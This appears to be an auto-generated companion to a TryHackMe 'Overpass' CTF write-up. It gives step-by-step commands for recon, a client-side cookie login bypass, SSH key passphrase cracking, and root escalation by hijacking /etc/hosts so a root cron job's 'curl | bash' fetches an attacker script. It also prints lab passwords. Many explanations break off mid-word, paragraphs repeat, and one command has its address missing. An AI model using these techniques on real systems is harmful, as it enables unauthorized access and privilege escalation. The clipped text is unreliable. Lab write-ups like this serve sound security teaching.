# Overpass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-67298A824B8C616E`
> Repository: Aymwvn/CTF-Writeups
> Original path: web/thm_overpass/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_overpass/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** TryHackMe
**Difficulty:** beginner

## Description

Broken Authentication (OWASP Top 10) — a class of vulnerability where the *client* is trusted to decide whether a login succeeded, instead of the server enforcing that decision. If the client-side code sets a "logged in" state based on loosely-checked conditions (e.g. "if the response isn't literally the string 'Incorrect credentials', treat it as success"), an attacker doesn't need real credentials — they just need to make the client believe the check passed. Session cookies as trust tokens — many apps store a SessionToken cookie after login and treat its mere *presence* as proof of authentication, rather than validating it server-side on every request. If the server never actually verifies

## Concept

Reproduce the documented solution for Overpass and recover the flag.

## Objective

Reproduce the documented solution for Overpass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 10/10 snippets parsed; none executed.

## Indicators

- Nmap enumeration · Web directory brute-forcing (gobuster) · Client-side JavaScript source review · Broken Authentication exploitation (OWASP Top 10) · SSH private key passphrase cr

## Tools

nmap, gobuster, dirb, curl, netcat, python, file, john, cyberchef

## Phases

### recon: 1. Reconnaissance — Port Scan

Results — 2 open ports: Why this matters: a Go-based web server on port 80 plus SSH means the entry point is almost certainly the web app itself — either a vulnerability in its custom logic, or a set of credentials/keys exposed somewhere in it that unlock SSH.

```bash
nmap -sV -O {target_ip}
```

### recon: 2. Web Recon — The Overpass "Password Manager"

Browsed to the site directly: The site markets itself as Overpass, a password manager built by a group of Computer Science students, claiming passwords are "never transmitted over the internet" and protected by "Military Grade" encryption — language that (correctly) reads as a red flag for a CTF box rather than a real security claim. Ran directory enumeration to map out the app's structure: Notable finds: /admin.html and /admin/ — an administrator area /login.js — the client-side logic handling

```bash
gobuster dir -u http://{target_ip}/ \
  -w /usr/share/wordlists/dirb/common.txt \
  -x php,html,txt,js \
  -t 30 \
  -o gobuster.txt
```

### exploitation: 3. Bypassing Authentication — Client-Trusted Session Logic

Visited /admin.html and found a standard username/password login form: Rather than trying to brute-force it, viewed the source of /login.js to understand exactly how login is validated: The relevant logic: Why this is exploitable: the client only checks for one specific failure string. *Any* other response — including a malformed request, an error, or literally nothing meaningful — falls into the else branch, which blindly sets a SessionToken cookie and redirects to /admin. The server-side /admi

```javascript
const response = await postData("/api/login", creds);
const statusOrCookie = await response.text();
if (statusOrCookie === "Incorrect credentials") {
    loginStatus.textContent = "Incorrect Credentials";
    passwordBox.value = "";
} else {
    Cookies.set("SessionToken", statusOrCookie);
    window.location = "/admin";
}
```

**Expected:** view-source:http://{target_ip}/login.js

### exploitation: 3. Bypassing Authentication — Client-Trusted Session Logic (command 2)

Visited /admin.html and found a standard username/password login form: Rather than trying to brute-force it, viewed the source of /login.js to understand exactly how login is validated: The relevant logic: Why this is exploitable: the client only checks for one specific failure string. *Any* other response — including a malformed request, an error, or literally nothing meaningful — falls into the else branch, which blindly sets a SessionToken cookie and redirects to /admin. The server-side /admi

```javascript
Cookies.set("SessionToken", "")
```

**Expected:** view-source:http://{target_ip}/login.js

### analysis: 5. Cracking the SSH Key Passphrase

Saved the key locally as id_rsa, converted it into a crackable hash, and ran it against rockyou.txt: Then used the recovered passphrase to SSH in as james: Result: the passphrase cracked to james13, and the SSH session dropped straight into a shell as james on ip-10-129-177-146 (Ubuntu 20.04.6 LTS).

```bash
python3 /usr/share/john/ssh2john.py id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
```

### analysis: 5. Cracking the SSH Key Passphrase (command 2)

Saved the key locally as id_rsa, converted it into a crackable hash, and ran it against rockyou.txt: Then used the recovered passphrase to SSH in as james: Result: the passphrase cracked to james13, and the SSH session dropped straight into a shell as james on ip-10-129-177-146 (Ubuntu 20.04.6 LTS).

```bash
ssh -i id_rsa james@{target_ip}
```

### flag_recovery: 6. User Flag and Initial Home Directory Enumeration

Home directory contents included todo.txt, user.txt, and a hidden .overpass file. user flag: Not captured — the cat user.txt command was issued but the flag value was cut off before it rendered in the screenshot.

```bash
ls -la
cat user.txt
```

### privilege_escalation: 7. Finding the Privilege Escalation Vector — Root's Cron Job

todo.txt includes a note from James about "Paradox" and an automated build script: "Ask Paradox how he got the automated build script working and where the builds go. They're not updating on the website" And /etc/crontab reveals exactly that build process, running as root, every minute: Why this is the privilege escalation vector: this is a root-owned cron job that fetches a script by hostname (overpass.thm, not a hardcoded IP) and pipes it straight into bash with zero integrity checking, once e

```bash
cat todo.txt
cat /etc/crontab
```

**Expected:** * * * * * root curl overpass.thm/downloads/src/buildscript.sh | bash

### exploitation: 8. Decoding the `.overpass` File

Back in James' home directory, a hidden .overpass file contained an unreadable, encoded string: Recognized the character pattern as likely ROT47 and decoded it in CyberChef using the ROT47 operation: Decoding it revealed a JSON blob: Why: this is a set of leftover/internal credentials embedded in the app's data — its exact intended use inside Overpass wasn't pursued further, since the /etc/hosts + cron path (below) was the confirmed route to root, but it's a good example of secrets hiding in pla

```bash
cat .overpass
```

**Expected:** [{"name":"System","pass":"saydrawnlyingpicture"}]

### analysis: 9. Weaponizing the Cron Job — `/etc/hosts` Hijack

Checked the permissions and current content of /etc/hosts: Critical finding: /etc/hosts is -rw-rw-rw- — world writable — and currently maps overpass.thm to 127.0.0.1 (i.e. the box resolves its own hostname to itself). Since the root cron job resolves overpass.thm through this exact file before making its curl request, overwriting this single line redirects that request to any machine of the attacker's choosing: Drafted an initial low-risk proof-of-concept payload to confirm the redirect actually

```bash
ls -l /etc/hosts
cat /etc/hosts
```

### analysis: 9. Weaponizing the Cron Job — `/etc/hosts` Hijack (command 2)

Checked the permissions and current content of /etc/hosts: Critical finding: /etc/hosts is -rw-rw-rw- — world writable — and currently maps overpass.thm to 127.0.0.1 (i.e. the box resolves its own hostname to itself). Since the root cron job resolves overpass.thm through this exact file before making its curl request, overwriting this single line redirects that request to any machine of the attacker's choosing: Drafted an initial low-risk proof-of-concept payload to confirm the redirect actually

```bash
vim /etc/hosts
# change: 127.0.0.1 overpass.thm  →   overpass.thm
```

### analysis: 9. Weaponizing the Cron Job — `/etc/hosts` Hijack (command 3)

Checked the permissions and current content of /etc/hosts: Critical finding: /etc/hosts is -rw-rw-rw- — world writable — and currently maps overpass.thm to 127.0.0.1 (i.e. the box resolves its own hostname to itself). Since the root cron job resolves overpass.thm through this exact file before making its curl request, overwriting this single line redirects that request to any machine of the attacker's choosing: Drafted an initial low-risk proof-of-concept payload to confirm the redirect actually

```bash
echo 'cat /root/root.txt > /home/james/stuff.txt' > downloads/src/buildscript.sh
cat downloads/src/buildscript.sh
grep overpass.thm /etc/hosts
```

## Lessons Learned

- Client-side "authentication" is not authentication.
- The entire admin login bypass here came down to reading login.js and noticing the pass/fail decision was made in the browser, not the server.
- Any time a login flow can be fully understood by reading unminified client JavaScript, that's a strong signal the real check might be missing or misplaced — server-side session validation has to happen on *every* protected request, not just be inferred from a cookie's mere presence.
- A leaked private key is only half a credential.
- Finding the RSA key in the admin panel didn't grant access by itself — the encryption passphrase still had to be cracked.
- This is a good reminder that "encrypted" artifacts found during recon are often crackable with a standard wordlist, and ssh2john + John the Ripper is the standard toolchain for that specific artifact type.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `web/thm_overpass/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/web/thm_overpass/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
